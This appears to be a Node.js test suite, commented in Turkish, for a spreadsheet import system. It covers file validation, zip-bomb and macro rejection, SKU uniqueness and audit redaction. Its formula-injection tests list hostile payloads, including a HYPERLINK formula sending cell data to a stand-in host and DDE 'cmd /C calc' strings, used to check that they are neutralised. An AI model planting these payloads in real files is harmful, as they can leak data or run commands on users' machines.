// Excel sistemi — 1. aşama: dosya doğrulama (XLSX / CSV), zip-bomb ve makro koruması, formül enjeksiyonu,
// SKU tekilliği (API + migration), denetim kaydı maskeleme. Ağ kullanılmaz; örnek dosyalar test içinde üretilir.
import { test, describe, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { readdirSync, readFileSync } from 'node:fs';
import path from 'node:path';
import Database from 'better-sqlite3';
import ExcelJS from 'exceljs';
import JSZip from 'jszip';

const { readSpreadsheet, detectFileType, parseCsv, detectDelimiter, decodeText, cellValue, SpreadsheetError, LIMITS } = await import('../src/spreadsheet/files.js');
const { safeCell, unguardText, csvField, isDangerousText } = await import('../src/spreadsheet/safety.js');
const { redactDetail } = await import('../src/audit.js');
const { skuKey } = await import('../src/company/service.js');

async function xlsx(rows, { sheet = 'Ürünler', extra } = {}) {
  const wb = new ExcelJS.Workbook();
  const ws = wb.addWorksheet(sheet);
  for (const r of rows) ws.addRow(r);
  extra?.(wb, ws);
  return Buffer.from(await wb.xlsx.writeBuffer());
}
const rejects = async (p, code) => {
  const err = await p.then(
    () => null,
    (e) => e,
  );
  assert.ok(err instanceof SpreadsheetError, `SpreadsheetError bekleniyordu: ${err?.message}`);
  if (code) assert.equal(err.code, code, err.message);
  return err;
};

describe('XLSX okuma', () => {
  test('geçerli dosya: başlık, satır numaraları, tipler; formül hesaplanmaz, kayıtlı sonucu okunur', async () => {
    const buf = await xlsx(
      [
        ['Ürün listesi — Kasım 2026'], // başlık üstü açıklama satırı
        [],
        ['Ürün adı', 'SKU', 'Fiyat', 'Stok', 'Toplam'],
        ['Banyo havlusu', 'HVL-001', 3.85, 3000, null],
        ['El havlusu', 'HVL-002', 2.1, 0, null],
      ],
      {
        extra: (_wb, ws) => {
          ws.getCell('E4').value = { formula: 'C4*D4', result: 11550 };
          ws.getCell('E5').value = { formula: 'HYPERLINK("http://kotu.example","tıkla")', result: 'tıkla' };
        },
      },
    );
    const t = await readSpreadsheet(buf, 'urunler.xlsx');
    assert.equal(t.type, 'xlsx');
    assert.equal(t.sheetName, 'Ürünler');
    assert.deepEqual(t.headers, ['Ürün adı', 'SKU', 'Fiyat', 'Stok', 'Toplam']);
    assert.equal(t.headerLine, 3);
    assert.deepEqual(t.rows.map((r) => r.line), [4, 5]);
    assert.deepEqual(t.rows[0].cells, ['Banyo havlusu', 'HVL-001', 3.85, 3000, 11550]);
    assert.equal(t.rows[1].cells[4], 'tıkla', 'formül çalıştırılmaz, yalnızca kayıtlı değer');
    assert.match(t.hash, /^[0-9a-f]{64}$/);
  });

  test('başlıklar: boşluklar sadeleşir, harfler korunur, boş / tekrar eden başlık adlandırılır', async () => {
    const t = await readSpreadsheet(await xlsx([['  Bestand   ss  ', 'Kosten	satış', null, 'Kosten	satış'], ['a', 'b', 'c', 'd']]), 'b.xlsx');
    assert.deepEqual(t.headers, ['Bestand ss', 'Kosten satış', 'Sütun 3', 'Kosten satış (2)']);
  });

  test('sayfa seçimi, gizli olmayan ilk dolu sayfa, olmayan sayfa', async () => {
    const buf = await xlsx([['Ad'], ['A']], {
      sheet: 'Boş',
      extra: (wb) => {
        const s = wb.addWorksheet('Stok');
        s.addRow(['Ürün', 'Stok']);
        s.addRow(['Bornoz', 10]);
      },
    });
    assert.equal((await readSpreadsheet(buf, 'a.xlsx', { sheetName: 'Stok' })).rows[0].cells[0], 'Bornoz');
    assert.deepEqual((await readSpreadsheet(buf, 'a.xlsx')).sheets, ['Boş', 'Stok']);
    await rejects(readSpreadsheet(buf, 'a.xlsx', { sheetName: 'Yok' }), 'SHEET_NOT_FOUND');
  });

  test('zengin metin, köprü, hata hücresi ve tarih', () => {
    assert.equal(cellValue({ richText: [{ text: 'Kadife ' }, { text: 'bornoz' }] }), 'Kadife bornoz');
    assert.equal(cellValue({ text: 'site', hyperlink: 'http://x' }), 'site');
    assert.equal(cellValue({ error: '#DIV/0!' }), null);
    assert.ok(cellValue(new Date('2026-11-25')) instanceof Date);
    assert.equal(cellValue({ sharedFormula: 'A1', result: 5 }), 5);
    assert.equal(cellValue(Infinity), null);
  });

  test('boş dosya, yalnızca başlık, uzantısı xlsx ama içerik değil, bozuk zip', async () => {
    await rejects(readSpreadsheet(await xlsx([]), 'bos.xlsx'), 'EMPTY_FILE');
    assert.equal((await readSpreadsheet(await xlsx([['Ad', 'SKU']]), 'h.xlsx')).rows.length, 0);
    await rejects(readSpreadsheet(Buffer.from('Ad,SKU\nA,1'), 'sahte.xlsx'), 'INVALID_XLSX');
    const good = await xlsx([['Ad'], ['A']]);
    await rejects(readSpreadsheet(good.subarray(0, good.length - 40), 'kesik.xlsx'));
    const notWorkbook = new JSZip();
    notWorkbook.file('hello.txt', 'merhaba');
    await rejects(readSpreadsheet(await notWorkbook.generateAsync({ type: 'nodebuffer' }), 'zip.xlsx'), 'INVALID_XLSX');
  });

  test('makrolu dosya türleri ve vbaProject.bin içeren xlsx reddedilir', async () => {
    const buf = await xlsx([['Ad'], ['A']]);
    for (const name of ['m.xlsm', 'm.xls', 'm.xlsb']) assert.throws(() => detectFileType(buf, name), (e) => e.code === 'UNSUPPORTED_TYPE');
    const zip = await JSZip.loadAsync(buf);
    zip.file('xl/vbaProject.bin', Buffer.alloc(100, 1));
    await rejects(readSpreadsheet(await zip.generateAsync({ type: 'nodebuffer' }), 'gizli-makro.xlsx'), 'MACRO_FILE');
  });

  test('zip-bomb: açılmış boyut sınırı aşılırsa dosya açılmadan reddedilir', async () => {
    const zip = await JSZip.loadAsync(await xlsx([['Ad'], ['A']]));
    zip.file('xl/media/bomba.bin', Buffer.alloc(60 * 1024 * 1024, 0), { compression: 'DEFLATE', compressionOptions: { level: 9 } });
    const bomb = await zip.generateAsync({ type: 'nodebuffer', compression: 'DEFLATE' });
    assert.ok(bomb.length < LIMITS.maxBytes, 'sıkıştırılmış hali küçük');
    await rejects(readSpreadsheet(bomb, 'bomba.xlsx'), 'FILE_TOO_LARGE');
  });

  test('dış bağlantı içeren dosya okunur, bağlantı yok sayılır ve uyarı verilir', async () => {
    const zip = await JSZip.loadAsync(await xlsx([['Ad'], ['A']]));
    zip.file('xl/externalLinks/externalLink1.xml', '<externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>');
    const t = await readSpreadsheet(await zip.generateAsync({ type: 'nodebuffer' }), 'link.xlsx');
    assert.equal(t.rows.length, 1);
    assert.match(t.warnings.join(' '), /dış bağlantı/i);
  });

  test('sınırlar: dosya boyutu, satır ve sütun sayısı', async () => {
    assert.throws(() => detectFileType(Buffer.alloc(LIMITS.maxBytes + 1), 'b.csv'), (e) => e.code === 'FILE_TOO_LARGE');
    const limits = { ...LIMITS, maxRows: 50, maxCols: 5 };
    const many = await xlsx([['Ad'], ...Array.from({ length: 51 }, (_, i) => [`Ürün ${i}`])]);
    await rejects(readSpreadsheet(many, 'cok.xlsx', { limits }), 'TOO_MANY_ROWS');
    const wide = await xlsx([Array.from({ length: 6 }, (_, i) => `S${i}`), Array.from({ length: 6 }, () => 1)]);
    await rejects(readSpreadsheet(wide, 'genis.xlsx', { limits }), 'TOO_MANY_COLUMNS');
    const csv = Buffer.from(['Ad', ...Array.from({ length: 51 }, (_, i) => `U${i}`)].join('\n'));
    await rejects(readSpreadsheet(csv, 'cok.csv', { limits }), 'TOO_MANY_ROWS');
  });

  test('büyük dosya: 20.000 satır sınır içinde okunur', async () => {
    const rows = [['Ürün adı', 'SKU', 'Fiyat', 'Stok'], ...Array.from({ length: 20_000 }, (_, i) => [`Ürün ${i}`, `SKU-${i}`, 1 + (i % 100) / 10, i])];
    const t0 = Date.now();
    const t = await readSpreadsheet(await xlsx(rows), 'buyuk.xlsx');
    assert.equal(t.rows.length, 20_000);
    assert.equal(t.rows.at(-1).cells[1], 'SKU-19999');
    assert.ok(Date.now() - t0 < 30_000, 'makul sürede okunur');
  });
});

describe('CSV okuma', () => {
  test('virgül, noktalı virgül, sekme; tırnak içinde ayırıcı / satır sonu; "" kaçışı', async () => {
    assert.equal(detectDelimiter('Ad;SKU;Fiyat\nA;1;2'), ';');
    assert.equal(detectDelimiter('Ad\tSKU\nA\t1'), '\t');
    assert.equal(detectDelimiter('"a;b",c,d\n'), ',');
    assert.deepEqual(parseCsv('a,"b,c","d ""e"""\r\n1,"çok\nsatır",3\n', ','), [
      ['a', 'b,c', 'd "e"'],
      ['1', 'çok\nsatır', '3'],
    ]);
    const t = await readSpreadsheet(Buffer.from('Ürün adı;SKU;Fiyat\nBanyo havlusu;HVL-001;3,85\n\nBornoz;BRN-1;12\n'), 'u.csv');
    assert.equal(t.type, 'csv');
    assert.deepEqual(t.headers, ['Ürün adı', 'SKU', 'Fiyat']);
    assert.deepEqual(t.rows.map((r) => r.line), [2, 4]);
    assert.equal(t.rows[0].cells[2], '3,85', 'CSV değerleri metin olarak gelir; sayı dönüşümü doğrulamada');
  });

  test('kodlama: UTF-8 BOM, Windows-1254 (Türkçe Excel), UTF-16', () => {
    assert.equal(decodeText(Buffer.concat([Buffer.from([0xef, 0xbb, 0xbf]), Buffer.from('Şişe,ığdır')])), 'Şişe,ığdır');
    assert.equal(decodeText(Buffer.from([0xde, 0x69, 0xfe, 0x65])), 'Şişe');
    assert.equal(decodeText(Buffer.concat([Buffer.from([0xff, 0xfe]), Buffer.from('Ürün', 'utf16le')])), 'Ürün');
  });

  test('ikili içerik / zip CSV gibi yüklenemez; kapanmamış tırnak hata verir; bilinmeyen uzantı', async () => {
    assert.throws(() => detectFileType(Buffer.from([0x41, 0x00, 0x42]), 'x.csv'), (e) => e.code === 'INVALID_CSV');
    const zipBuf = await xlsx([['A']]);
    assert.throws(() => detectFileType(zipBuf, 'x.csv'), (e) => e.code === 'INVALID_CSV');
    assert.throws(() => detectFileType(Buffer.from('a'), 'x.exe'), (e) => e.code === 'UNSUPPORTED_TYPE');
    assert.throws(() => detectFileType(Buffer.alloc(0), 'x.csv'), (e) => e.code === 'EMPTY_FILE');
    await rejects(readSpreadsheet(Buffer.from('Ad,SKU\n"A,1\n'), 'k.csv'), 'INVALID_CSV');
  });
});

describe('formül enjeksiyonu', () => {
  const payloads = ['=HYPERLINK("http://kotu.example?d="&A1,"tıkla")', '+cmd|" /C calc"!A0', '-2+3+cmd|" /C calc"!A0', '@SUM(1+1)*cmd|" /C calc"!A0', '\t=1+1', '\r=1+1', '＝1+1'];
  test('dışa aktarımda tehlikeli metin başına tek tırnak alır; sayı / tarih / normal metin değişmez', () => {
    for (const p of payloads) {
      assert.ok(isDangerousText(p), p);
      assert.equal(safeCell(p), `'${p}`);
      assert.equal(unguardText(safeCell(p)), p, 'yeniden içe aktarımda koruma tırnağı kalkar');
    }
    assert.equal(safeCell(-5), -5);
    assert.equal(safeCell('Banyo havlusu'), 'Banyo havlusu');
    assert.equal(unguardText("'normal"), "'normal");
    assert.equal(csvField('=1+1'), "'=1+1");
    assert.equal(csvField('a;b', ';'), '"a;b"');
    assert.equal(csvField('a "b"'), '"a ""b"""');
  });

  test('içe aktarımda formül hücreleri çalıştırılmaz (yalnızca kayıtlı sonuç; sonuç yoksa boş)', async () => {
    const buf = await xlsx([['Ad', 'Fiyat'], ['A', null]], { extra: (_wb, ws) => (ws.getCell('B2').value = { formula: 'WEBSERVICE("http://kotu.example")' }) });
    const t = await readSpreadsheet(buf, 'f.xlsx');
    assert.equal(t.rows[0].cells[1], null);
  });
});

describe('SKU anahtarı ve denetim kaydı', () => {
  test('SKU anahtarı: boşluk / büyük-küçük harf farkı aynı kod; Türkçe harfler korunur; boş → null', () => {
    assert.equal(skuKey(' hvl 001 '), 'HVL001');
    assert.equal(skuKey('HVL\t001'), 'HVL001');
    assert.equal(skuKey('ışık-1'), 'ışıK-1');
    assert.equal(skuKey(''), null);
    assert.equal(skuKey(null), null);
  });

  test('denetim kaydı gizli alanları maskeler', () => {
    assert.deepEqual(redactDetail({ file: 'a.xlsx', refreshToken: 'x', nested: { apiKey: 'y', n: 1 }, list: [{ password: 'p' }] }), {
      file: 'a.xlsx',
      refreshToken: '***',
      nested: { apiKey: '***', n: 1 },
      list: [{ password: '***' }],
    });
  });
});

describe('excel_system migration', () => {
  const migrationsDir = path.join(process.cwd(), 'prisma', 'migrations');
  const dirs = readdirSync(migrationsDir, { withFileTypes: true }).filter((d) => d.isDirectory()).map((d) => d.name).sort();
  const sql = (name) => readFileSync(path.join(migrationsDir, name, 'migration.sql'), 'utf8');

  test('mevcut ürünlerin SKU anahtarı doldurulur; aynı firmadaki tekrar silinmez, yalnızca en eskisi anahtar alır', () => {
    const db = new Database(':memory:');
    db.pragma('foreign_keys = ON');
    const excel = dirs.findIndex((d) => d.endsWith('_excel_system'));
    for (const d of dirs.slice(0, excel)) db.exec(sql(d));
    db.prepare(`INSERT INTO companies (id, name, updatedAt) VALUES ('c1','A',CURRENT_TIMESTAMP), ('c2','B',CURRENT_TIMESTAMP)`).run();
    const p = db.prepare(`INSERT INTO products (id, companyId, name, sku, createdAt, updatedAt) VALUES (?, ?, ?, ?, ?, CURRENT_TIMESTAMP)`);
    p.run('p1', 'c1', 'Havlu', 'hvl 001', '2026-01-01 10:00:00');
    p.run('p2', 'c1', 'Havlu kopya', 'HVL001', '2026-02-01 10:00:00');
    p.run('p3', 'c2', 'Başka firma', 'HVL-001'.replace('-', ''), '2026-01-01 10:00:00');
    p.run('p4', 'c1', 'Kodsuz', null, '2026-01-01 10:00:00');
    p.run('p5', 'c1', 'Boş kod', '  ', '2026-01-01 10:00:00');
    db.exec(sql(dirs[excel]));
    const rows = Object.fromEntries(db.prepare('SELECT id, skuKey FROM products').all().map((r) => [r.id, r.skuKey]));
    assert.deepEqual(rows, { p1: 'HVL001', p2: null, p3: 'HVL001', p4: null, p5: null });
    assert.equal(db.prepare('SELECT COUNT(*) c FROM products').get().c, 5, 'hiçbir ürün silinmez');
    assert.throws(() => db.prepare(`INSERT INTO products (id, companyId, name, skuKey, updatedAt) VALUES ('p6','c1','x','HVL001',CURRENT_TIMESTAMP)`).run(), /UNIQUE/);
    for (const t of ['import_jobs', 'import_changes', 'audit_logs', 'microsoft_connections', 'synced_workbooks', 'orders', 'order_lines']) {
      assert.ok(db.prepare(`SELECT name FROM sqlite_master WHERE type='table' AND name=?`).get(t), t);
    }
    assert.ok(db.prepare(`SELECT name FROM pragma_table_info('oauth_states') WHERE name = 'provider'`).get(), 'oauth_states.provider');
  });
});

describe('ürün API: SKU tekilliği ve firma izolasyonu', () => {
  let testDb;
  let server;
  let base;
  before(async () => {
    const { createApp } = await import('../src/app.js');
    const { createTestDb } = await import('./helpers/db.js');
    const { loadConfig } = await import('../src/config.js');
    const { createEmailService } = await import('../src/email/service.js');
    const { createMemoryProvider } = await import('../src/email/providers.js');
    testDb = await createTestDb();
    const config = loadConfig({ NODE_ENV: 'test', APP_URL: 'http://app.test' }, process.cwd());
    const email = createEmailService({ provider: createMemoryProvider(), from: 'T <t@example.test>', appUrl: 'http://app.test', appName: 'EasyHustle' });
    const app = createApp({ db: testDb.db, email, config, limits: { auth: 1000 }, mailDeps: { agent: null, sync: async () => ({}) } });
    server = await new Promise((r) => {
      const s = app.listen(0, () => r(s));
    });
    base = `http://127.0.0.1:${server.address().port}`;
  });
  after(async () => {
    await new Promise((r) => server?.close(r));
    await testDb?.cleanup();
  });
  async function company(n) {
    let cookie = '';
    const c = async (p, { method = 'GET', body } = {}) => {
      const res = await fetch(base + p, { method, headers: { ...(body ? { 'Content-Type': 'application/json' } : {}), ...(cookie ? { Cookie: cookie } : {}) }, body: body ? JSON.stringify(body) : undefined });
      const set = res.headers.getSetCookie().find((x) => x.startsWith('ita_session='));
      if (set) cookie = set.split(';')[0];
      const t = await res.text();
      return { status: res.status, data: t ? JSON.parse(t) : null };
    };
    assert.equal((await c('/api/auth/register', { method: 'POST', body: { name: `F${n}`, email: `sku${n}@ornek.com`, password: 'guclu-sifre-2026' } })).status, 201);
    const { company: co } = (await c('/api/companies/current')).data;
    return { c, path: `/api/companies/${co.id}` };
  }

  test('aynı firmada aynı SKU (boşluk / harf farkıyla) 409; başka firmada serbest; güncellemede de kontrol', async () => {
    const A = await company(1);
    const B = await company(2);
    const p1 = await A.c(`${A.path}/products`, { method: 'POST', body: { name: 'Banyo havlusu', sku: 'HVL-001' } });
    assert.equal(p1.status, 201);
    const dup = await A.c(`${A.path}/products`, { method: 'POST', body: { name: 'Kopya', sku: ' hvl-001 ' } });
    assert.equal(dup.status, 409);
    assert.equal(dup.data.code, 'SKU_TAKEN');
    assert.equal((await B.c(`${B.path}/products`, { method: 'POST', body: { name: 'Başka firma', sku: 'HVL-001' } })).status, 201);
    const p2 = await A.c(`${A.path}/products`, { method: 'POST', body: { name: 'El havlusu', sku: 'HVL-002' } });
    assert.equal((await A.c(`${A.path}/products/${p2.data.product.id}`, { method: 'PUT', body: { name: 'El havlusu', sku: 'hvl-001' } })).status, 409);
    assert.equal((await A.c(`${A.path}/products/${p2.data.product.id}`, { method: 'PUT', body: { name: 'El havlusu', sku: 'HVL-003' } })).status, 200);
    assert.equal((await A.c(`${A.path}/products`, { method: 'POST', body: { name: 'Kodsuz 1' } })).status, 201);
    assert.equal((await A.c(`${A.path}/products`, { method: 'POST', body: { name: 'Kodsuz 2' } })).status, 201, 'SKU boşsa tekillik aranmaz');
    assert.equal((await B.c(`${A.path}/products`)).status, 404, 'başka firmanın ürünleri görülemez');
  });
});
